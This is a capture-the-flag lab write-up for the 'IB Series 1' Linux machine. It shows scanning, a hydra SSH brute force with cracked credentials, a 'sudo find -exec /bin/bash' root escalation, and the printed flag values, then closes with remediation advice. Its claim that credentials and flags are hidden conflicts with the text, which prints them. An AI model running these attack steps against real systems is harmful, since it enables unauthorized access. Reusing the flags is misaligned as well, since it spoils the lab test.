
# IB Series 1 – Misconfiguration Analysis and Exploitation

![Category](https://img.shields.io/badge/Category-Network%20Penetration%20Testing-blue)
![Platform](https://img.shields.io/badge/Platform-Kali%20Linux-black)
![Focus](https://img.shields.io/badge/Focus-Privilege%20Escalation-red)
![Status](https://img.shields.io/badge/Status-Completed-success)


## Project Overview

This project demonstrates a practical penetration testing assessment of the **IB Series 1** Linux machine in an authorized CTF lab environment. The objective was to identify exposed services, enumerate the target, and discover potential security weaknesses.

The assessment involved network scanning, service enumeration, web reconnaissance, SSH authentication testing, and Linux privilege escalation. By exploiting the identified weaknesses, initial access was obtained and root-level privileges were successfully achieved.

> Note: Sensitive lab details, including the target IP address, port information, usernames, passwords, and flag values, have been hidden in this public write-up to maintain confidentiality and prevent unauthorized reuse of the information. These details are available only in the authorized CTF lab environment.


## Tools & Technologies

The following tools were used during the assessment:

| Tool | Purpose |
|---|---|
| Kali Linux | Penetration Testing Environment |
| ARP Scan | Network Discovery |
| Nmap | Port and Service Enumeration |
| Web Browser | Web Application Reconnaissance |
| Hydra | SSH Authentication Testing |
| SSH | Remote System Access |
| GTFOBins | Linux Privilege Escalation Reference |


## Assessment Methodology
### 1. Target Information

| Parameter | Details |
|---|---|
| Machine Name | IB Series 1 |
| IP Address | 10.10.10.51 |
| Hostname | ian |
| Operating System | Ubuntu 14.04.5 LTS |
| Open Ports | 22, 80 |
| SSH Service | OpenSSH 6.6.1p1 |
| Web Server | Apache 2.4.7 |
| Initial Access | SSH |
| Privilege Escalation | Sudo Misconfiguration |
| Final Access | Root |

### 2. Identified Security Weaknesses
The following security weaknesses were identified during the assessment.

| ID | Security Finding | Severity |
|---|---|---|
| F-01 | Username information exposed through a web application hint | Low |
| F-02 | Weak SSH password allowing password-based access | High |
| F-03 | Excessive sudo permissions assigned to the `find` binary | Critical |

*Severity ratings are indicative assessment ratings based on the observed impact in this lab environment.*

### 3. Vulnerability Assessment & Exploitation
---
#### 3.1 Network Discovery

**Objective:** Identify active devices in the local network.

Command:

```bash
sudo arp-scan --localnet
```

The target machine was discovered with the IP address `10.10.10.51`.

**Evidence:**

![IP Discovery](Screenshots/1.findingip.png)

#### 3.2 Port & Service Enumeration

**Objective:** Identify open ports and running services.

Command:

```bash
nmap 10.10.10.51 -sV
```

**Identified Services:**

| Port | Service | Version |
|---|---|---|
| 22 | SSH | OpenSSH 6.6.1p1 |
| 80 | HTTP | Apache 2.4.7 |

The scan identified SSH and HTTP services running on the target machine.

**Evidence:**

![Nmap Service Scan](Screenshots/2.servicescan.png)

#### 3.3 Web Application Enumeration

**Objective:** Identify useful information exposed by the web application.

**Target URL:**
          http://10.10.10.51

A hint was discovered on the webpage. By decoding the hint using the NATO phonetic alphabet, the valid username `bell` was identified.

**Security Finding:** Information Disclosure.

**Evidence:**

![Web Enumeration](Screenshots/3.webenumeration.png)

#### 3.4 SSH Authentication Testing

**Objective:** Identify weak SSH credentials.

Hydra was used with the rockyou.txt wordlist to test SSH authentication in the authorized lab environment.

Command:

```bash
hydra -l bell -P /usr/share/wordlists/rockyou.txt ssh://10.10.10.51
```

**Discovered Lab Credentials:**

- Username: `bell`
- Password: `shadow`

The weak password allowed successful SSH authentication.

**Security Finding:** Weak Password Policy.

**Evidence:**

![Hydra Password Discovery](Screenshots/4.hydra.png)

#### 3.5 Initial Access – SSH Login

The discovered credentials were used to establish an SSH connection.

Command:

```bash
ssh bell@10.10.10.51
```

Successful authentication provided shell access to the target system as the `bell` user.

**Evidence:**

![SSH Login](Screenshots/5.ssh%20login.png)

#### 3.6 User Flag Retrieval

After obtaining initial access, the user's home directory was examined.

Commands:

```bash
whoami
cat userflag.txt
```

The user flag was successfully retrieved.

**User Flag:**

```text
f4e690f638c01bd8a19fb1349d40519c
```

**Evidence:**

![User Flag](Screenshots/6.userflag.png)

### 4 . Privilege Escalation – Sudo Misconfiguration

---

**Objective:** Identify possible privilege escalation paths.

The following command was executed to inspect the user's sudo permissions.

```bash
sudo -l
```

The assessment revealed that the `bell` user was permitted to execute `/usr/bin/find` with root privileges.

The GTFOBins reference was used to identify the privilege escalation technique.

Command:

```bash
sudo find . -exec /bin/bash \; -quit
```

The command successfully provided a root shell.

**Security Finding:** Excessive Sudo Privileges.

**Impact:** An unprivileged user with access to the vulnerable sudo configuration could obtain root-level access, resulting in complete system compromise.

**Evidence:**

![Sudo Privileges](Screenshots/7.sudorights.png)


#### 4.1 Root Flag Retrieval

After successful privilege escalation, root access was verified.

Commands:

```bash
whoami
cd /root
ls
cat rootflag.txt
```

The `whoami` command confirmed root-level access.

The root flag was successfully retrieved.

**Root Flag:**

```text
c8aaf0f3189e000006c305bbfcbeb790
```

**Evidence:**

![Root Flag](Screenshots/8.rootflag.png)


### 5. Security Impact
---
The identified security weaknesses could allow an attacker to compromise the target Linux system.

- **Unauthorized Access:** Weak SSH credentials could allow unauthorized remote access to the system.
- **Account Compromise:** Exposed username information could help attackers identify valid system accounts.
- **Privilege Escalation:** Excessive sudo permissions could allow a standard user to obtain root-level access.
- **Sensitive Information Exposure:** Root-level access could expose confidential files, system configurations, and other sensitive information.
- **Complete System Compromise:** Combining these weaknesses could result in full control of the target machine, affecting system confidentiality, integrity, and availability.

### 6. Remediation Recommendations
----
The following security improvements are recommended to prevent similar vulnerabilities:

1. **Secure Web Applications:** Remove sensitive information and account-related hints from publicly accessible pages.
2. **Strengthen Authentication:** Enforce strong, unique passwords and implement appropriate SSH authentication protections.
3. **Secure SSH Configuration:** Prefer key-based authentication and restrict remote login access.
4. **Review Sudo Permissions:** Remove unnecessary privileged access to binaries such as `find`.
5. **Apply Least Privilege:** Grant users only the permissions required to perform their responsibilities.
6. **Continuous Security Auditing:** Perform regular vulnerability assessments and configuration reviews.
7. **Monitor System Activity:** Monitor authentication failures, SSH access, and privileged command execution.


### 7. Final Result
----
The penetration testing assessment was successfully completed within the authorized CTF lab environment.

**Key Outcomes:**

- Identified exposed network services through enumeration.
- Discovered a valid username through web enumeration.
- Identified weak SSH credentials.
- Successfully obtained initial access to the Linux system.
- Identified excessive sudo privileges.
- Successfully escalated privileges from a standard user to root.
- Retrieved both user and root flags.

-----

**Disclaimer:**  This project was performed in an authorized CTF lab environment for educational and cybersecurity learning purposes only.

-----

**Focus Areas:** Linux Security | Vulnerability Assessment | Penetration Testing | Privilege Escalation
